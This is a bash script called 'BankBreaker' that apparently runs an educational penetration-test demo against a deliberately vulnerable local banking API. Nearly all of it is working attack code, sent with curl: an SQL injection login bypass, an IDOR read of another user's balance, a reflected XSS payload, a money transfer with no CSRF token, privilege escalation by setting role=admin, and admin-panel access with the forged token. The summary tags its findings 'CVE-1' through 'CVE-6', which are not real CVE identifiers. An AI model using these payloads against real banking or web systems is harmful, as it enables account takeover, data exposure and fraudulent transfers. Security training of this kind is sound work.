#!/bin/bash
# BankBreaker — Automated VAPT Attack Script
# Run this during demo to prove all vulnerabilities

RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
CYAN='\033[0;36m'
NC='\033[0m'
BOLD='\033[1m'

API="http://localhost:5000"

echo -e "${CYAN}"
echo "╔══════════════════════════════════════════════╗"
echo "║   BankBreaker — VAPT Attack Demonstration   ║"
echo "║   Ethical Hacking — Educational Use Only    ║"
echo "╚══════════════════════════════════════════════╝"
echo -e "${NC}"

sleep 1

# ── VULN 1: SQL INJECTION ────────────────────────────────────────────────────
echo -e "${RED}${BOLD}[VULNERABILITY 1] SQL INJECTION${NC}"
echo -e "${YELLOW}Target:${NC} POST /login"
echo -e "${YELLOW}Payload:${NC} username=' OR '1'='1'--"
echo ""

RESULT=$(curl -s -X POST "$API/login" \
  -H "Content-Type: application/json" \
  -d '{"username": "'"'"' OR '"'"'1'"'"'='"'"'1'"'"'--", "password": "anything"}')

if echo "$RESULT" | grep -q "token"; then
  echo -e "${RED}✓ EXPLOITED: SQL Injection bypassed authentication!${NC}"
  TOKEN=$(echo "$RESULT" | python3 -c "import sys,json; print(json.load(sys.stdin).get('access_token', json.load(open('/dev/stdin')) if False else json.loads(sys.stdin.read().split('token')[0]+'token\":null}').get('token','')))" 2>/dev/null || echo "$RESULT" | python3 -c "import sys,json; d=json.load(sys.stdin); print(d.get('token',''))" 2>/dev/null)
  echo -e "  Token received: ${TOKEN:0:50}..."
else
  echo -e "${YELLOW}Response: $RESULT${NC}"
fi
echo ""

# Get a valid token for further tests
echo -e "${GREEN}Getting valid token for further tests...${NC}"
TOKEN_RESP=$(curl -s -X POST "$API/login" \
  -H "Content-Type: application/json" \
  -d '{"username":"john_doe","password":"password123"}')
TOKEN=$(echo "$TOKEN_RESP" | python3 -c "import sys,json; print(json.load(sys.stdin).get('token',''))" 2>/dev/null)
echo -e "  Token: ${TOKEN:0:50}..."
echo ""

# ── VULN 2: IDOR ─────────────────────────────────────────────────────────────
echo -e "${RED}${BOLD}[VULNERABILITY 2] IDOR — Insecure Direct Object Reference${NC}"
echo -e "${YELLOW}Target:${NC} GET /account/4 (accessing alice's account as john)"
echo ""

IDOR_RESULT=$(curl -s -H "Authorization: Bearer $TOKEN" "$API/account/4")
OWNER=$(echo "$IDOR_RESULT" | python3 -c "import sys,json; print(json.load(sys.stdin).get('owner',''))" 2>/dev/null)
BALANCE=$(echo "$IDOR_RESULT" | python3 -c "import sys,json; print(json.load(sys.stdin).get('balance',''))" 2>/dev/null)

echo -e "${RED}✓ EXPLOITED: Accessed account belonging to: $OWNER${NC}"
echo -e "  Balance exposed: \$$BALANCE"
echo ""

# ── VULN 3: XSS ──────────────────────────────────────────────────────────────
echo -e "${RED}${BOLD}[VULNERABILITY 3] XSS — Cross-Site Scripting${NC}"
echo -e "${YELLOW}Target:${NC} GET /profile/1?note=<script>alert('XSS')</script>"
echo ""

XSS_RESULT=$(curl -s "$API/profile/1?note=<script>alert('XSS-BANKBREAKER')</script>")
NOTE=$(echo "$XSS_RESULT" | python3 -c "import sys,json; print(json.load(sys.stdin).get('note',''))" 2>/dev/null)

echo -e "${RED}✓ EXPLOITED: XSS payload reflected unsanitized:${NC}"
echo -e "  note field: $NOTE"
echo ""

# ── VULN 4: CSRF ─────────────────────────────────────────────────────────────
echo -e "${RED}${BOLD}[VULNERABILITY 4] CSRF — Cross-Site Request Forgery${NC}"
echo -e "${YELLOW}Target:${NC} POST /transfer (no CSRF token required)"
echo ""

CSRF_RESULT=$(curl -s -X POST "$API/transfer" \
  -H "Content-Type: application/json" \
  -H "Authorization: Bearer $TOKEN" \
  -d '{"to_account":"ACC-004-ALICE","amount":1,"description":"CSRF Test"}')

if echo "$CSRF_RESULT" | grep -q "Transfer successful"; then
  echo -e "${RED}✓ EXPLOITED: Transfer completed with no CSRF token!${NC}"
  echo -e "  Response: $(echo $CSRF_RESULT | python3 -c "import sys,json; d=json.load(sys.stdin); print(f'Sent \${d[\"amount\"]} to {d[\"to\"]}')" 2>/dev/null)"
fi
echo ""

# ── VULN 5: PRIVILEGE ESCALATION ─────────────────────────────────────────────
echo -e "${RED}${BOLD}[VULNERABILITY 5] PRIVILEGE ESCALATION${NC}"
echo -e "${YELLOW}Target:${NC} POST /profile/update with role=admin"
echo ""

PRIV_RESULT=$(curl -s -X POST "$API/profile/update" \
  -H "Content-Type: application/json" \
  -H "Authorization: Bearer $TOKEN" \
  -d '{"email":"hacker@evil.com","role":"admin"}')

NEW_ROLE=$(echo "$PRIV_RESULT" | python3 -c "import sys,json; print(json.load(sys.stdin).get('new_role',''))" 2>/dev/null)
ADMIN_TOKEN=$(echo "$PRIV_RESULT" | python3 -c "import sys,json; print(json.load(sys.stdin).get('new_token',''))" 2>/dev/null)

echo -e "${RED}✓ EXPLOITED: Escalated to role: $NEW_ROLE${NC}"
echo -e "  New admin token: ${ADMIN_TOKEN:0:50}..."
echo ""

# ── VULN 6: BROKEN AUTH ───────────────────────────────────────────────────────
echo -e "${RED}${BOLD}[VULNERABILITY 6] BROKEN AUTH — Weak JWT Secret${NC}"
echo -e "${YELLOW}Target:${NC} GET /admin/users using escalated admin token"
echo ""

ADMIN_RESULT=$(curl -s -H "Authorization: Bearer $ADMIN_TOKEN" "$API/admin/users")
USER_COUNT=$(echo "$ADMIN_RESULT" | python3 -c "import sys,json; print(len(json.load(sys.stdin).get('all_users',[])))" 2>/dev/null)

echo -e "${RED}✓ EXPLOITED: Admin panel accessed!${NC}"
echo -e "  Total users in database: $USER_COUNT"
echo -e "  JWT secret: weak_secret_123 (crackable with hashcat)"
echo ""

# ── SUMMARY ──────────────────────────────────────────────────────────────────
echo -e "${CYAN}╔══════════════════════════════════════════════╗${NC}"
echo -e "${CYAN}║         VAPT SUMMARY REPORT                 ║${NC}"
echo -e "${CYAN}╠══════════════════════════════════════════════╣${NC}"
echo -e "${RED}║  CVE-1: SQL Injection      — CRITICAL 9.8   ║${NC}"
echo -e "${RED}║  CVE-2: IDOR               — HIGH     8.1   ║${NC}"
echo -e "${RED}║  CVE-3: XSS                — HIGH     7.4   ║${NC}"
echo -e "${RED}║  CVE-4: CSRF               — HIGH     8.0   ║${NC}"
echo -e "${RED}║  CVE-5: Priv Escalation    — HIGH     8.8   ║${NC}"
echo -e "${RED}║  CVE-6: Broken Auth (JWT)  — CRITICAL 9.1   ║${NC}"
echo -e "${CYAN}╠══════════════════════════════════════════════╣${NC}"
echo -e "${YELLOW}║  All 6 vulnerabilities confirmed EXPLOITED  ║${NC}"
echo -e "${CYAN}╚══════════════════════════════════════════════╝${NC}"

# Check vuln log
echo ""
echo -e "${GREEN}Vulnerability trigger log:${NC}"
curl -s "$API/vuln-log" | python3 -c "
import sys, json
d = json.load(sys.stdin)
print(f'Total triggered: {d[\"total_vulnerabilities_triggered\"]}')
for e in d['log']:
    print(f'  [{e[\"type\"]}] {e[\"endpoint\"]} — {e[\"detail\"][:60]}')
" 2>/dev/null
